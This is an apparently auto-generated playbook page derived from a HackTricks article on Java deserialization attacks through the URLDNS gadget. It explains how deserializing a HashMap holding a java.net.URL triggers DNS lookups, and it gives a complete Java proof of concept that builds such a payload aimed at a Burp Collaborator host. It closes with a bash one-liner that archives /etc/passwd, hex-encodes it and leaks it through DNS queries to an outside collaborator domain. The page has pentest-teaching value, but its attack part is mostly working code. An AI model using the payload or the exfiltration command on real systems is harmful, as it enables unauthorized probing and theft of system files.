# Java DNS Deserialization, GadgetProbe and Java Deserialization Scanner

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B0BBC2AD53F1C3F3`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a HashMap that is going to be deserialized. This is because at the end of the readObject function from HashMap this code is executed: It is going the execute putVal with every value inside the HashMap. B

## Concept

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a HashMap that is going to be deserialized. This is because at the end of the readObject function from HashMap this code is executed: It is going the execute putVal with every value inside the HashMap. B

## Objective

Reproduce the documented solution for Java DNS Deserialization, GadgetProbe and Java Deserialization Scanner and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- DNS request on deserialization
- DNS request on deserialization (command 2)
- DNS request on deserialization (command 3)
- URLDNS payload code example

## Tools

burpsuite, file

## Phases

### analysis: DNS request on deserialization

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a H

```java
public final class URL implements java.io.Serializable {
```

**Expected:** private void readObject(java.io.ObjectInputStream s)
        throws IOException, ClassNotFoundException {
        [   ...   ]
    for (int i = 0; i < mappings; i++) {
        [   ...   ]
        putVal(hash(key), key, value, false, false);
    }
...
protected int hashCode(URL u) {
        int h = 0;

        // Generate the protocol part.
        String protocol = u.getProtocol();
        if (protocol != null)
            h += protocol.hashCode();

        // Generate the host part.
        InetAddress addr = getHostAddress(u);
        [   ...   ]

### analysis: DNS request on deserialization (command 2)

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a H

```java
static final int hash(Object key) {
    int h;
    return (key == null) ? 0 : (h = key.hashCode()) ^ (h >>> 16);
}
```

**Expected:** private void readObject(java.io.ObjectInputStream s)
        throws IOException, ClassNotFoundException {
        [   ...   ]
    for (int i = 0; i < mappings; i++) {
        [   ...   ]
        putVal(hash(key), key, value, false, false);
    }
...
protected int hashCode(URL u) {
        int h = 0;

        // Generate the protocol part.
        String protocol = u.getProtocol();
        if (protocol != null)
            h += protocol.hashCode();

        // Generate the host part.
        InetAddress addr = getHostAddress(u);
        [   ...   ]

### analysis: DNS request on deserialization (command 3)

The class java.net.URL implements Serializable, this means that this class can be serialized. This class have a curious behaviour. From the documentation: “Two hosts are considered equivalent if both host names can be resolved into the same IP addresses”.\ Then, every-time an URL object calls any of the functions equals or hashCode a DNS request to get the IP Address is going to be sent. Calling the function hashCode from an URL object is fairly easy, it's enough to insert this object inside a H

```java
public synchronized int hashCode() {
        if (hashCode != -1)
            return hashCode;

        hashCode = handler.hashCode(this);
        return hashCode;
```

**Expected:** private void readObject(java.io.ObjectInputStream s)
        throws IOException, ClassNotFoundException {
        [   ...   ]
    for (int i = 0; i < mappings; i++) {
        [   ...   ]
        putVal(hash(key), key, value, false, false);
    }
...
protected int hashCode(URL u) {
        int h = 0;

        // Generate the protocol part.
        String protocol = u.getProtocol();
        if (protocol != null)
            h += protocol.hashCode();

        // Generate the host part.
        InetAddress addr = getHostAddress(u);
        [   ...   ]

### analysis: URLDNS payload code example

You can find the URDNS payload code from ysoserial here. However, just for make it easier to understand how to code it I created my own PoC (based on the one from ysoserial):

```java
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.InetAddress;
import java.net.URLConnection;
import java.net.URLStreamHandler;
import java.util.HashMap;
import java.net.URL;

public class URLDNS {
	public static void GeneratePayload(Object instance, String file)
            throws Exception {
        //Serialize the constructed payload and write it to the file
        File f = new File(file);
        ObjectOutputStream out = new ObjectOutputStream(new FileOutputStream(f));
        out.writeObject(instance);
        out.flush();
        out.close();
    }
	public static void payloadTest(String file) throws Exception {
        //Read the written payload and deserialize it
        ObjectInputStream in = new ObjectInputStream(new FileInputStream(file));
        Object obj = in.readObject();
        System.out.println(obj);
        in.close();
    }
	
	public static void main(final String[] args) throws Exception {
		String url = "http://3tx71wjbze3ihjqej2tjw7284zapye.burpcollaborator.net";
		HashMap ht = new HashMap(); // HashMap that will contain the URL
		URLStreamHandler handler = new SilentURLStreamHandler();
    URL u = new URL(null, url, handler); // URL to use as the Key
    ht.put(u, url); //The value can be anything that is Serializable, URL as the key is what triggers the DNS lookup.

    // During the put above, the URL's hashCode is calculated and cached.
    // This resets that so the next time hashCode is called a DNS lookup will be triggered.
    final Field field = u.getClass().getDeclaredField("hashCode");
    field.setAccessible(true);
		field.set(u, -1);
		
		//Test the payloads
		GeneratePayload(ht, "C:\\Users\\Public\\payload.serial");
	}
}

class SilentURLStreamHandler extends URLStreamHandler {

    protected URLConnection openConnection(URL u) throws IOException {
        return null;
    }

    protected synchronized InetAddress getHostAddress(URL u) {
        return null;
    }
}
```

### exfiltration: Java Deserialization DNS Exfil information

Make your payload execute something like the following:

```bash
(i=0;tar zcf - /etc/passwd | xxd -p -c 31 | while read line; do host $line.$i.cl1k22spvdzcxdenxt5onx5id9je73.burpcollaborator.net;i=$((i+1)); done)
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
